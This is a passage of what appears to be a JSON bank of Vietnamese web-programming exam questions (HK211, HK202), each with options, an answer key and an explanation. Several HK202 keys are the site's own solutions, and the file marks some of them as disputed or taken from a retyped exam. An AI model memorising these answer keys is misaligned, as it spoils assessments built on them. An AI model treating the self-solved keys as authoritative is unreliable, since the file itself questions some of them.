   "why": "1. `$x == 2`: so sánh 1 với 2, sai.\n2. `$x = 2`: đây là phép **gán**, giá trị là 2 nên coi là đúng. In `$x` = **2**.\n**Tránh nhầm:** `=` gán, `==` so sánh giá trị, `===` so sánh cả kiểu.",
   "lo": "L.O.2.1",
   "exam": 49,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 50",
   "q": "Chọn phát biểu đúng về Cookies?",
   "options": [
    "Cookies được lưu trữ cho mỗi domain có bộ nhớ không giới hạn",
    "Không thể xoá các Cookies khi chưa đến thời gian hết hạn",
    "Cookies là các file văn bản (text) lưu trữ trên máy tính người dùng và chứa những thông tin dùng cho mục đích theo dõi",
    "Cookies là các file văn bản (text) lưu trữ trên web server và chứa những thông tin dùng cho mục đích theo dõi"
   ],
   "key": [
    2
   ],
   "source": "Đề HK211, câu 50",
   "why": "Cookie ở **máy người dùng**, mỗi cookie khoảng 4KB, người dùng xóa lúc nào cũng được. Thứ nằm trên server là session.",
   "lo": "L.O.2.2",
   "exam": 50,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 51",
   "q": "Ngôn ngữ javascript có thể được sử dụng trong trường hợp nào dưới đây?",
   "options": [
    "Thay đổi hình ảnh hiển thị trên trang web",
    "Đọc dữ liệu lưu trữ trong session của trang web",
    "Kết nối với hệ quản trị cơ sở dữ liệu MySQL",
    "Tất cả các đáp án trên đều đúng"
   ],
   "key": [
    0
   ],
   "source": "Đề HK211, câu 51",
   "why": "JavaScript ở đây là JS **trong trình duyệt**. Nó đổi được `img.src`, nhưng không đọc được `$_SESSION` (nằm trên server) và không nối thẳng tới MySQL.",
   "lo": "L.O.1.2",
   "exam": 51,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 52",
   "q": "Phát biểu nào sau đây là **sai** về ngôn ngữ javascript?",
   "options": [
    "Chương trình javascript chạy trong trang web không thể đọc hay ghi đè nội dung của các tập tin trên máy của người dùng",
    "Chương trình javascript chạy trong trang web có thể thay đổi được nội dung của tất cả các tài liệu được nhúng trong phần tử iframe",
    "Javascript là ngôn ngữ lập trình dựa trên đối tượng (object-based scripting language)",
    "Ngôn ngữ lập trình javascript có phân biệt chữ hoa, chữ thường"
   ],
   "key": [
    1
   ],
   "source": "Đề HK211, câu 52",
   "why": "**Same-Origin Policy** chỉ cho JS sửa iframe **cùng nguồn** (cùng giao thức, tên miền, cổng). Từ \"tất cả\" làm câu này sai.",
   "lo": "L.O.1.2",
   "exam": 52,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 53",
   "q": "Mã trạng thái phản hồi HTTP 301 có tác dụng?",
   "options": [
    "Thông báo cho biết không cần truyền lại các tài nguyên được yêu cầu",
    "Thông báo rằng các trang web hoặc URL đã chuyển hướng vĩnh viễn sang một địa chỉ mới",
    "Thông báo tài nguyên yêu cầu truy cập chỉ có thể truy cập được khi có sử dụng proxy",
    "Thông báo rằng các trang web hoặc URL đã chuyển hướng tạm thời sang một địa chỉ mới"
   ],
   "key": [
    1
   ],
   "source": "Đề HK211, câu 53",
   "why": "• **301** vĩnh viễn (tốt cho SEO)\n• **302** tạm thời\n• **304** không đổi, dùng lại bản cache\n• **305** phải dùng proxy",
   "lo": "L.O.1.1",
   "exam": 53,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 54",
   "q": "Từ khoá nào sau đây không tồn tại trong câu truy vấn MySQL?",
   "options": [
    "FETCH",
    "REVOKE",
    "LIKE",
    "JOIN"
   ],
   "key": [
    0
   ],
   "source": "Đề HK211, câu 54",
   "why": "LMS chấm **FETCH**: việc lấy từng dòng là của hàm PHP (`mysqli_fetch_assoc`), không phải câu truy vấn. `REVOKE` thu hồi quyền, `LIKE` so mẫu, `JOIN` nối bảng.\n**Lưu ý:** MySQL có `FETCH` bên trong stored procedure khi dùng cursor, nhưng không dùng trong truy vấn thường.",
   "lo": "L.O.3.2",
   "exam": 54,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 55",
   "q": "Kết quả trong console là gì?\n```js\nconsole.log([1, 2,,, , 3].length);\n```",
   "options": [
    "Báo lỗi cú pháp",
    "6",
    "5",
    "3"
   ],
   "key": [
    1
   ],
   "source": "Đề HK211, câu 55",
   "why": "Mỗi dấu phẩy kết thúc một vị trí: 1 | 2 | trống | trống | trống | 3 → **6** phần tử.\n**Tránh nhầm:** một dấu phẩy **ở cuối** thì bị bỏ qua: `[1,2,]` có độ dài 2.",
   "lo": "L.O.1.2",
   "exam": 55,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 56",
   "q": "Nguyên nhân phổ biến dẫn đến các cuộc tấn công buffer overflows, cross-site scripting, SQL Injection trong ứng dụng web?",
   "options": [
    "Ứng dụng web xử lý lỗi không đầy đủ",
    "Cấu hình web server không đúng",
    "Ứng dụng web không sử dụng các phương pháp xác thực người dùng",
    "Dữ liệu đầu vào của người dùng không được kiểm tra"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 56",
   "why": "Điểm chung của cả ba: **tin dữ liệu người dùng gửi lên** (unvalidated input). Quy tắc: luôn kiểm tra ở server, kể cả khi đã kiểm tra bằng JS.",
   "lo": "L.O.4.3",
   "exam": 56,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 57",
   "q": "Hàm javascript nào dưới đây chuyển đổi một chuỗi theo định dạng JSON thành một object",
   "options": [
    "`JSON.object()`",
    "`JSON.parse()`",
    "`JSON.toObject()`",
    "`JSON.stringify()`"
   ],
   "key": [
    1
   ],
   "source": "Đề HK211, câu 57",
   "why": "• `JSON.parse(chuỗi)` → object\n• `JSON.stringify(object)` → chuỗi\nBên PHP: `json_decode` (chuỗi → mảng hoặc object), `json_encode` (mảng → chuỗi).",
   "lo": "L.O.1.2",
   "exam": 57,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 58",
   "q": "Các cuộc tấn công Cross-Site Scripting có thể xảy ra trên ứng dụng web được hiện thực bằng ngôn ngữ nào ở phía Server?",
   "options": [
    "PHP",
    "Java",
    "Python",
    "Tất cả đều đúng"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 58",
   "why": "XSS chạy ở **trình duyệt**. Server viết bằng ngôn ngữ nào mà in dữ liệu người dùng ra HTML không mã hóa thì đều bị.",
   "lo": "L.O.4.3",
   "exam": 58,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 59",
   "q": "Đáp án nào dưới đây là chuỗi được viết theo đúng cú pháp JSON?",
   "options": [
    "`{ \"record\":{\"name\":Alex, \"age\":21, \"city\":London} }`",
    "`{ \"record\"={\"name\":\"Alex\", \"age\":21, \"city\":\"London\"} }`",
    "`{ record :{\"name\":\"Alex\", \"age\":21, \"city\":\"London\"} }`",
    "`{ \"record\":{\"name\":\"Alex\", \"age\":21, \"city\":\"London\"} }`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 59",
   "why": "Khóa và chuỗi phải trong nháy kép, số thì không cần. A thiếu nháy ở Alex và London, B dùng `=`, C khóa `record` thiếu nháy.",
   "lo": "L.O.1.1",
   "exam": 59,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 60",
   "q": "Câu truy vấn nào cập nhật tất cả các record có name là \"BK\" thành \"BKHCM\" trong bảng university?",
   "options": [
    "`MODIFY university SET name = 'BKHCM' INTO name = 'BK'`",
    "`UPDATE university SET name = 'BK' INTO name = 'BKHCM'`",
    "`MODIFY university SET name = 'BKHCM' WHERE name = 'BK'`",
    "`UPDATE university SET name = 'BKHCM' WHERE name = 'BK'`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 60",
   "why": "Mẫu: `UPDATE bảng SET cột = giá trị MỚI WHERE điều kiện CŨ`. Quên `WHERE` thì **mọi dòng** bị sửa.",
   "lo": "L.O.3.2",
   "exam": 60,
   "ex": "hk211"
  },
  {
   "section": "HK202 · Câu 1",
   "q": "Sử dụng thư viện jQuery trong javascript, `$(\"div#myDiv .para\")` sẽ trả về các phần tử nào sau đây?",
   "options": [
    "Các phần tử có `class=\"para\"` nằm bên trong các phần tử có tên thẻ là div và có `id=\"myDiv\"`",
    "Các phần tử có `class=\"para\"` hoặc có `id=\"myDiv\"`",
    "Các phần tử có `class=\"para\"` và có `id=\"myDiv\"`",
    "Các phần tử có `id=\"myDiv\"` nằm bên trong các phần tử có tên thẻ là div và có `class=\"para\"`"
   ],
   "key": [
    0
   ],
   "source": "Đề HK202, câu 1 (đề không kèm đáp án, trang tự giải)",
   "why": "Có **dấu cách** giữa `div#myDiv` và `.para` nên đây là quan hệ con cháu ở mọi cấp. Nếu viết `div#myDiv > .para` thì chỉ lấy con trực tiếp.",
   "lo": "L.O.1.2",
   "exam": 1,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 2",
   "q": "Hàm nào sau đây trong thư viện mysqli trả về số lượng hàng (rows) bị ảnh hưởng bởi các câu truy vấn INSERT, UPDATE, DELETE?",
   "options": [
    "`mysqli_num_rows()`",
    "`mysqli_changed_rows()`",
    "`mysqli_new_rows()`",
    "`mysqli_affected_rows()`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK202, câu 2 (đề không kèm đáp án, trang tự giải)",
   "why": "• `mysqli_affected_rows($conn)`: INSERT, UPDATE, DELETE. Tham số là **kết nối**.\n• `mysqli_num_rows($result)`: SELECT. Tham số là **kết quả**.",
   "lo": "L.O.3.3",
   "exam": 2,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 3",
   "q": "Đoạn mã PHP dưới đây sẽ xuất ra kết quả gì khi được thực thi?\n```php\n$op2 = \"BK\";\nfunction foo($op1) {\n    global $Op2;\n    echo $Op2 . $op1;\n}\n$var1 = \"foo\";\nfoo(\"HCM\");\n```",
   "options": [
    "HCM",
    "HCMBK",
    "BKHCM",
    "Lỗi"
   ],
   "key": [
    0
   ],
   "source": "Đề HK202, câu 3 (đề không kèm đáp án, trang tự giải)",
   "why": "Tên biến PHP **phân biệt hoa thường**: `$Op2` khác `$op2`. `global $Op2` tạo một biến toàn cục mới có giá trị `null`. `null . \"HCM\"` = **HCM**.\n**Tránh nhầm:** nếu viết đúng `global $op2;` và `echo $op2 . $op1;` thì kết quả là BKHCM.",
   "lo": "L.O.2.1",
   "exam": 3,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 4",
   "q": "Ứng dụng nào dưới đây không phải là một cỗ máy tìm kiếm web (search engine)?",
   "options": [
    "Altavista",
    "Yahoo",
    "Google",
    "Gmail"
   ],
   "key": [
    3
   ],
   "source": "Đề HK202, câu 4 (đề không kèm đáp án, trang tự giải)",
   "why": "Gmail là dịch vụ **thư điện tử**. Altavista là máy tìm kiếm ra đời trước Google, nay đã đóng.",
   "lo": "L.O.1.3",
   "exam": 4,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 5",
   "q": "Trong PHP ở phía server, chúng ta sử dụng hàm nào sau đây để đặt cookie trên trình duyệt web của người dùng?",
   "options": [
    "`setcookie()`",
    "`cookie()`",
    "`set_cookie()`",
    "`set()`"
   ],
   "key": [
    0
   ],
   "source": "Đề HK202, câu 5 (đề không kèm đáp án, trang tự giải)",
   "why": "`setcookie(tên, giá trị, thời hạn, đường dẫn, tên miền, secure, httponly)`. Viết liền, không có dấu gạch dưới. Phải gọi trước khi xuất HTML.",
   "lo": "L.O.2.2",
   "exam": 5,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 6",
   "q": "Loại cookie nào sau đây vẫn tồn tại ngay cả khi người dùng đóng trình duyệt web?",
   "options": [
    "Third-party",
    "Session",
    "Permanent",
    "Second-party"
   ],
   "key": [
    2
   ],
   "source": "Đề HK202, câu 6 (đề không kèm đáp án, trang tự giải)",
   "why": "**Permanent (persistent) cookie** có thời hạn `expires`. **Session cookie** không đặt thời hạn nên mất khi đóng trình duyệt.",
   "lo": "L.O.2.2",
   "exam": 6,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 7",
   "q": "Trong HTML5, thuộc tính `alt` của phần tử `img` dùng để định nghĩa văn bản sẽ được hiển thị khi?",
   "options": [
    "Hình ảnh không được chia sẻ",
    "Hình ảnh không được hiển thị",
    "Hình ảnh được chia sẻ",
    "Hình ảnh được hiển thị"
   ],
   "key": [
    1
   ],
   "source": "Đề HK202, câu 7 (đề không kèm đáp án, trang tự giải)",
   "why": "`alt` là văn bản **thay thế**: hiện khi ảnh lỗi, được trình đọc màn hình đọc lên, và giúp SEO hình ảnh.\n**Tránh nhầm:** `title` mới là chữ hiện ra khi rê chuột lên ảnh.",
   "lo": "L.O.1.2",
   "exam": 7,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 8",
   "q": "Trong HTML5, loại đối tượng lưu trữ web nào sau đây lưu trữ dữ liệu mà không có thời gian hết hạn?",
   "options": [
    "`window.webStorage`",
    "`window.localStorage`",
    "`window.sessionStorage`",
    "`window.localsessionStorage`"
   ],
   "key": [
    1
   ],
   "source": "Đề HK202, câu 8 (đề không kèm đáp án, trang tự giải)",
   "why": "• `localStorage`: không hết hạn, còn cho đến khi bị xóa.\n• `sessionStorage`: mất khi đóng tab.\nCả hai chỉ lưu **chuỗi**, muốn lưu object phải dùng `JSON.stringify`.",
   "lo": "L.O.1.2",
   "exam": 8,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 9",
   "q": "Đoạn mã PHP dưới đây sẽ xuất ra kết quả gì khi được thực thi?\n```php\n$i = 0;\nfor (++$i; ++$i; ++$i) {\n    echo $i;\n    if ($i >= 4) {\n        break;\n    }\n}\n```",
   "options": [
    "34",
    "22",
    "14",
    "24"
   ],
   "key": [
    3
   ],
   "source": "Đề HK202, câu 9 (đề không kèm đáp án, trang tự giải)",
   "why": "Chạy từng bước:\n1. Khởi tạo `++$i`: i = 1.\n2. Điều kiện `++$i`: i = 2, khác 0 nên đúng. In **2**.\n3. Cập nhật `++$i`: i = 3. Điều kiện `++$i`: i = 4, đúng. In **4**, rồi `break`.\nKết quả **24**.",
   "lo": "L.O.2.1",
   "exam": 9,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 10",
   "q": "Trong các loại đơn vị được sử dụng trong CSS3, loại nào định nghĩa giá trị tương đối với kích thước chữ của phần tử gốc của tài liệu?",
   "options": [
    "`ch`",
    "`ms`",
    "`rem`",
    "`rad`"
   ],
   "key": [
    2
   ],
   "source": "Đề HK202, câu 10 (đề không kèm đáp án, trang tự giải)",
   "why": "**rem = root em**: theo cỡ chữ của `<html>`. `em` theo cỡ chữ của phần tử cha (hoặc chính nó). Ví dụ html 16px thì `2rem` = 32px ở mọi nơi.",
   "lo": "L.O.1.2",
   "exam": 10,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 11",
   "q": "Chọn phát biểu đúng về Cookies?",
   "options": [
    "Cookies là các file văn bản (text) lưu trữ trên máy tính người dùng và chứa những thông tin dùng cho mục đích theo dõi",
    "Cookies được lưu trữ cho mỗi domain có bộ nhớ không giới hạn",
    "Cookies là các file nhị phân (binary) lưu trữ trên web server và chứa những thông tin dùng cho mục đích lưu trữ",
    "Cookies là các file văn bản (text) lưu trữ trên web server và chứa những thông tin dùng cho mục đích theo dõi"
   ],
   "key": [
    0
   ],
   "source": "Đề HK202, câu 11 (đề không kèm đáp án, trang tự giải)",
   "why": "Cookie ở **máy người dùng**, mỗi cookie khoảng 4KB, người dùng xóa lúc nào cũng được. Thứ nằm trên server là session.",
   "lo": "L.O.2.2",
   "exam": 11,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 12",
   "q": "Trong javascript và DOM, thuộc tính nào sau đây không tồn tại trong đối tượng `location`?",
   "options": [
    "`hostname`",
    "`host`",
    "`path`",
    "`protocol`"
   ],
   "key": [
    2
   ],
   "source": "Đề HK202, câu 12 (đề không kèm đáp án, trang tự giải)",
   "why": "Tên đúng là **pathname**. Với `https://a.com:8080/shop/list.php?p=2#top`:\n• `protocol` = `https:`\n• `host` = `a.com:8080`, `hostname` = `a.com`\n• `pathname` = `/shop/list.php`\n• `search` = `?p=2`, `hash` = `#top`",
   "lo": "L.O.1.2",
   "exam": 12,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 13",
   "q": "Cho trang web được áp dụng đoạn mã CSS dưới đây. Hãy chọn phát biểu đúng nhất?\n```css\n@media screen and (max-width: 992px) {\n  body { background-color: blue; }\n}\nbody { background-color: red; }\n```",
   "options": [
    "Màu nền là xanh (blue) trên tất cả các kích thước màn hình",
    "Màu nền là xanh (blue) khi thiết bị có độ rộng màn hình là 1024px",
    "Màu nền là đỏ (red) trên tất cả các kích thước màn hình",
    "Màu nền là xanh (blue) khi thiết bị có độ rộng màn hình là 640px"
   ],
   "key": [
    2
   ],
   "source": "Đề HK202, câu 13 (đề không kèm đáp án, trang tự giải)",
   "why": "`@media` **không làm tăng độ ưu tiên**. Hai quy tắc cùng chọn `body`, nên quy tắc viết **sau** thắng: luôn đỏ, kể cả ở 640px.\n**Tránh nhầm:** đề HK211 câu 8 đặt `@media` ở sau nên đáp án khác. Luôn nhìn thứ tự.",
   "lo": "L.O.1.2",
   "exam": 13,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 14",
   "q": "Trong HTML5, phần tử `<em>` có kiểu hiển thị (display) mặc định là?",
   "options": [
    "`inline-block`",
    "`flex`",
    "`block`",
    "`inline`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK202, câu 14 (đề không kèm đáp án, trang tự giải)",
   "why": "`<em>`, `<strong>`, `<span>`, `<a>`, `<b>`, `<i>` là **inline**. `<p>`, `<div>`, `<h1>`, `<ul>`, `<li>`, `<form>` nằm riêng một dòng.",
   "lo": "L.O.1.2",
   "exam": 14,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 15",
   "q": "Trong tài liệu HTML, các liên kết ở trạng thái đã viếng thăm (visited) có màu chữ mặc định là?",
   "options": [
    "Tím (#660099)",
    "Xanh (#0000FF)",
    "Đỏ (#FF0000)",
    "Đen (#000000)"
   ],
   "key": [
    0
   ],
   "source": "Đề HK202, câu 15 (đề không kèm đáp án, trang tự giải)",
   "why": "Mặc định: chưa vào là **xanh dương**, đã vào là **tím**, đang bấm (active) là **đỏ**.",
   "lo": "L.O.1.2",
   "exam": 15,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 16",
   "q": "Trong PHP, để xoá tất cả các biến trong session, chúng ta có thể sử dụng hàm nào sau đây?",
   "options": [
    "`session_destroy()`",
    "`session_unset()`",
    "`set()`",
    "Tất cả đều đúng"
   ],
   "key": [
    1
   ],
   "source": "Đề HK202, câu 16 (đề không kèm đáp án, trang tự giải)",
   "why": "• `session_unset()`: xóa **mọi biến** trong `$_SESSION`, phiên vẫn còn.\n• `session_destroy()`: hủy **phiên** trên server, nhưng không xóa các biến đang có trong `$_SESSION`.\n• `unset($_SESSION['x'])`: xóa một biến.\nĐăng xuất thì gọi cả hai: `session_unset(); session_destroy();`",
   "lo": "L.O.2.2",
   "exam": 16,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 17",
   "q": "Đoạn mã javascript bên dưới sẽ cho ra kết quả gì trong console?\n```js\nvar event = {};\nevent.Month = \"May\";\nthis = event;\nthis.day = 11;\nconsole.log(event.Month + \" --- \" + event.day);\n```",
   "options": [
    "Báo lỗi cú pháp",
    "May --- 11",
    "May --- undefined",
    "undefined --- 11"
   ],
   "key": [
    0
   ],
   "source": "Đề HK202, câu 17 (đề không kèm đáp án, trang tự giải)",
   "why": "`this` là từ khóa, **không gán được**. JS báo `SyntaxError: Invalid left-hand side in assignment` ngay khi đọc mã, nên không dòng nào chạy.",
   "lo": "L.O.1.2",
   "exam": 17,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 18",
   "q": "Đáp án nào sau đây là **không đúng** khi sử dụng CSS để định nghĩa hiệu ứng cho các phần tử được chọn?",
   "options": [
    "`P{line-height:250%;}`",
    "`*{margin:5px;}`",
    "`h1,h2,h3{color:black;}`",
    "`#{padding:10px;}`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK202, câu 18 (đề không kèm đáp án, trang tự giải)",
   "why": "Dấu `#` phải đi kèm **tên id**, ví dụ `#menu{...}`. Đứng một mình là sai cú pháp. `*` thì hợp lệ (chọn mọi phần tử), và tên thẻ trong HTML không phân biệt hoa thường nên `P` cũng được.",
   "lo": "L.O.1.2",
   "exam": 18,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 19",
   "q": "Tác vụ nào sau đây là tác vụ đầu tiên được thực thi ở phía server trong một trang web có sử dụng session?",
   "options": [
    "Kiểm tra một session hợp lệ có tồn tại hay không",
    "Xử lý thông tin người dùng lưu trữ trong session",
    "Bắt đầu một session mới",
    "Xoá thông tin session trước đó"
   ],
   "key": [
    0
   ],
   "source": "Đề HK202, câu 19 (đề không kèm đáp án, trang tự giải)",
   "why": "Khi gọi `session_start()`, PHP làm theo thứ tự:\n1. **Kiểm tra** request có mang mã phiên hợp lệ không.\n2. Có thì nạp lại dữ liệu cũ.\n3. Không có thì mới tạo phiên mới.",
   "lo": "L.O.2.2",
   "exam": 19,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 20",
   "q": "Giả sử chúng ta muốn thiết kế các phần tử block xếp chồng lên nhau thành nhiều lớp, thuộc tính CSS nào sẽ quy định thứ tự các lớp?",
   "options": [
    "`d-index`",
    "`z-index`",
    "`x-index`",
    "`s-index`"
   ],
   "key": [
    1
   ],
   "source": "Đề HK202, câu 20 (đề không kèm đáp án, trang tự giải)",
   "why": "`z-index` lớn hơn thì nằm trên. Nó chỉ có tác dụng với phần tử có `position` khác `static` (hoặc là flex/grid item).",
   "lo": "L.O.1.2",
   "exam": 20,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 21",
   "q": "Phát biểu nào sau đây là đúng về ngôn ngữ javascript",
   "options": [
    "Javascript là ngôn ngữ lập trình dựa trên đối tượng (object-based scripting language)",
    "Sử dụng ngôn ngữ javascript ta có thể lập trình điều khiển trình duyệt web",
    "Ngôn ngữ lập trình javascript không có phân biệt chữ hoa, chữ thường",
    "Câu A và C đúng"
   ],
   "key": [
    0
   ],
   "source": "Đề HK202, câu 21 (đề không kèm đáp án, trang tự giải)",
   "why": "A là định nghĩa chuẩn. C sai vì JS **có** phân biệt hoa thường, nên D cũng sai.\n**Lưu ý:** B gây tranh cãi, vì JS điều khiển được một phần trình duyệt qua BOM (`window.open`, `history.back`) nhưng không toàn bộ. Đề không kèm đáp án; trang chọn A vì đề HK211 cũng coi câu này là phát biểu đúng.",
   "lo": "L.O.1.2",
   "exam": 21,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 22",
   "q": "Cho mã nguồn dưới đây, hãy cho biết màu của dòng chữ \"Môn học Lập trình web\"?\n```html\n<style>\n  .text span { color: red }\n  span { color: blue }\n  h1 { color: green }\n  h1 span { color: black }\n  p span { color: yellow }\n  span.text { color: green }\n  h1 > span { color: orange }\n</style>\n<h1><div><p>\n  <span class=\"text\">Môn học Lập trình web</span>\n</p></div></h1>\n```",
   "options": [
    "Màu xanh lá cây (green)",
    "Màu đỏ (red)",
    "Màu cam (orange)",
    "Màu xanh dương (blue)"
   ],
   "key": [
    0
   ],
   "source": "Đề HK202, câu 22 (đề không kèm đáp án, trang tự giải)",
   "why": "1. Không khớp: `.text span` (span không nằm trong .text), `h1 > span` (không phải con trực tiếp).\n2. Khớp: `span` (0,0,1), `h1 span` (0,0,2), `p span` (0,0,2), `span.text` **(0,1,1)**.\n`span.text` cao nhất nên chữ **xanh lá**.",
   "lo": "L.O.1.2",
   "exam": 22,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 23",
   "q": "Thẻ HTML nào sau đây được sử dụng để tạo ra một checkbox?",
   "options": [
    "`<checkbox>`",
    "`<input type=\"check\">`",
    "`<check>`",
    "`<input type=\"checkbox\">`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK202, câu 23 (đề không kèm đáp án, trang tự giải)",
   "why": "Giá trị `type` là **checkbox** viết đủ. Muốn chọn một trong nhiều thì dùng `type=\"radio\"` cùng `name`.",
   "lo": "L.O.1.2",
   "exam": 23,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 24",
   "q": "Kết quả hiển thị trên màn hình trình duyệt là gì?\n```html\n<head id=\"myHead\"><title>My title</title></head>\n<body>\n  <p name=\"head\" id=\"demo\"></p>\n  <script>\n    function myFunction() {\n      var x = document.head.id;\n      document.getElementById(\"demo\").innerHTML = x;\n    }\n    myFunction()\n  </script>\n</body>\n```",
   "options": [
    "demo",
    "myHead",
    "undefined",
    "error"
   ],
   "key": [
    1
   ],
   "source": "Đề HK202, câu 24 (đề không kèm đáp án, trang tự giải)",
   "why": "`document.head` là phần tử `<head>`, `.id` là `\"myHead\"`. Giá trị này được ghi vào thẻ `<p id=\"demo\">`. Thuộc tính `name=\"head\"` của `<p>` chỉ để gài bẫy.",
   "lo": "L.O.1.2",
   "exam": 24,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 25",
   "q": "Đoạn mã PHP dưới đây sẽ xuất ra kết quả gì khi được thực thi?\n```php\n$x = 1;\nif ($x == 2) {\n    echo \"BK\";\n} elseif ($x = 2) {\n    echo $x;\n} else {\n    echo \"HCM\";\n}\n```",
   "options": [
    "2HCM",
    "HCM",
    "2",
    "BK"
   ],
   "key": [
    2
   ],
   "source": "Đề HK202, câu 25 (đề không kèm đáp án, trang tự giải)",
   "why": "1. `$x == 2`: so sánh 1 với 2, sai.\n2. `$x = 2`: đây là phép **gán**, giá trị là 2 nên coi là đúng. In `$x` = **2**.\n**Tránh nhầm:** `=` gán, `==` so sánh giá trị, `===` so sánh cả kiểu.",
   "lo": "L.O.2.1",
   "exam": 25,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 26",
   "q": "Khi sử dụng `$.ajax()`, `$.get()`, `$.post()` của jQuery, tham số bắt buộc phải khai báo là?",
   "options": [
    "`data`",
    "`headers`",
    "`url`",
    "`method`"
   ],
   "key": [
    2
   ],
   "source": "Đề HK202, câu 26 (đề không kèm đáp án, trang tự giải)",
   "why": "Phải biết gửi tới **đâu**. `method` mặc định là GET; `data` và `headers` là tùy chọn.",
   "lo": "L.O.1.2",
   "exam": 26,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 27",
   "q": "Công nghệ nào sau đây không được sử dụng khi hiện thực AJAX?",
   "options": [
    "CSS",
    "DOM",
    "DHTML",
    "Flash"
   ],
   "key": [
    3
   ],
   "source": "Đề HK202, câu 27 (đề không kèm đáp án, trang tự giải)",
   "why": "Slide chương 6 liệt kê công nghệ của AJAX: HTML, JavaScript, DHTML, DOM. **Flash** là plugin riêng của Adobe, đã ngừng hỗ trợ từ cuối 2020.",
   "lo": "L.O.1.2",
   "exam": 27,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 28",
   "q": "Có bao nhiêu lỗi trong đoạn `<body>` dưới đây?\n```html\n<section>\n  <link href=\"style.css\" type=\"stylesheet\" title=\"center\"/>\n  <h2>\n    Hệ thống &amp; Mạng máy Tính/h2>\n    Bộ môn ra đời khi khoa mới thành lập</p>\n    <h3 class=\"center\">\n      Liên hệ\n  </h2>\n  <p class=\"center\">Nhà A3, Khoa KH &amp; KT Máy tính</p>\n  <p class=\"center\" style=\"font-weight:bold\" Điện thoại: 865-8689</p>\n</section>\n```",
   "options": [
    "2 lỗi",
    "3 lỗi",
    "4 lỗi",
    "1 lỗi",
    "Đáp án khác"
   ],
   "key": [
    4
   ],
   "source": "Đề HK202, câu 28 (đề không kèm đáp án, trang tự giải)",
   "why": "Đếm theo đúng chữ trong đề:\n1. `<link>` thiếu `rel=\"stylesheet\"`, viết nhầm vào `type`.\n2. `/h2>` thiếu dấu `<`.\n3. `</p>` không có thẻ mở.\n4. `<h3>` không có thẻ đóng.\n5. Thẻ `<p ... style=\"...\"` cuối thiếu dấu `>`.\nNgoài ra cuối trang đề gốc còn `</htal`. Tổng cộng **hơn 4 lỗi**.\n**Lưu ý:** tệp đề là bản gõ lại, có thể sai so với đề thật. Đề HK211 dùng cùng trang này và chấm 1 lỗi (thẻ `link`).",
   "lo": "L.O.4.2",
   "exam": 28,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 29",
   "q": "Để ngăn chặn tấn công SQL Injection trong ứng dụng web, một trong những cách chúng ta có thể làm là?",
   "options": [
    "Mã hoá thông tin lưu trữ trong cookie",
    "Mã hoá thông tin mật khẩu của người dùng",
    "Kiểm tra dữ liệu đầu vào của người dùng",
    "Đặt mật khẩu mạnh cho người dùng truy xuất cơ sở dữ liệu"
   ],
   "key": [
    2
   ],
   "source": "Đề HK202, câu 29 (đề không kèm đáp án, trang tự giải)",
   "why": "SQL Injection xảy ra vì dữ liệu nhập bị ghép thẳng vào câu SQL. Vì vậy phải kiểm tra đầu vào, và tốt nhất là dùng **prepared statement**. Mật khẩu mạnh hay mã hóa không ngăn được việc chèn câu lệnh.",
   "lo": "L.O.4.3",
   "exam": 29,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 30",
   "q": "Chọn phát biểu đúng nhất về phần tử meta mô tả (description) trong tài liệu HTML?",
   "options": [
    "Phần tử meta mô tả chứa thông tin mô tả được hiển thị phía trên URL của trang web trong trang kết quả tìm kiếm của Google",
    "Phần tử meta mô tả chứa danh sách từ khoá của trang web",
    "Thông tin trong phần tử meta mô tả không xuất hiện trong trang kết quả tìm kiếm của Google",
    "Phần tử meta mô tả chứa thông tin mô tả ngắn về trang web"
   ],
   "key": [
    3
   ],
   "source": "Đề HK202, câu 30 (đề không kèm đáp án, trang tự giải)",
